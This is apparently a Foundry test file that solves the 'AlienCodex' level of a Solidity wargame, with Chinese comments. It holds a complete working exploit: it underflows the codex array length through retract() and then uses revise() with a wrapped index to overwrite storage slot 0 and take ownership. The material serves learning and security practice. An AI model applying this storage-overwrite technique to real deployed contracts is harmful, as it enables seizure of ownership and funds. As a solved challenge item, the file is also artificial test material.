// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";

interface IAlienCodex {
    function makeContact() external;
    function record(bytes32 _content) external;
    function retract() external;
    function revise(uint256 i, bytes32 _content) external;
    function owner() external view returns (address);
    function contact() external view returns (bool);
}

interface IAlienCodexFactory {
    function createInstance(address _player) external payable returns (address);
    function validateInstance(address payable _instance, address _player) external view returns (bool);
}

// Level 19: AlienCodex（Solidity 0.5 无 checked arithmetic + 无数组越界检查）
// 1. retract() 把 codex.length 从 0 下溢为 2^256-1 → 数组覆盖全部存储空间
// 2. revise() 无越界检查，写 slot keccak256(1)+i；取 i 使回绕到 slot 0
// 3. slot 0 打包布局：低 160 位 = _owner，位 160 = contact → 写入时保留 contact=true
contract Level19_AlienCodex_Test is Test {
    address public player = makeAddr("player");
    IAlienCodexFactory public factory;
    IAlienCodex public instance;

    function setUp() public {
        bytes memory code = vm.getCode("AlienCodexFactory.sol:AlienCodexFactory");
        address addr;
        assembly {
            addr := create(0, add(code, 0x20), mload(code))
        }
        require(addr != address(0), "deploy factory failed");
        factory = IAlienCodexFactory(addr);
        instance = IAlienCodex(factory.createInstance(player));
    }

    function test_Solve() public {
        // 开局：owner 是 factory 部署者
        assertTrue(instance.owner() != player, "player should not start as owner");

        // ① 先 makeContact，否则 contacted modifier 拦住一切
        vm.prank(player);
        instance.makeContact();
        assertTrue(instance.contact(), "contact not set");

        // ② retract 下溢：length 0 → 2^256-1
        vm.prank(player);
        instance.retract();

        // ③ 计算写 slot 0 的索引：i = 2^256 - keccak256(1)（回绕到 0）
        uint256 arrayStart = uint256(keccak256(abi.encode(uint256(1))));
        uint256 indexToSlot0 = type(uint256).max - arrayStart + 1;

        // ④ 写入时保留 slot 0 的 contact 位（位 160），低 160 位换成 player
        bytes32 content =
            bytes32(uint256(uint160(player))) | bytes32(uint256(1) << 160);

        vm.prank(player);
        instance.revise(indexToSlot0, content);

        assertEq(instance.owner(), player, "ownership not taken");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 19 not cleared"
        );
    }
}
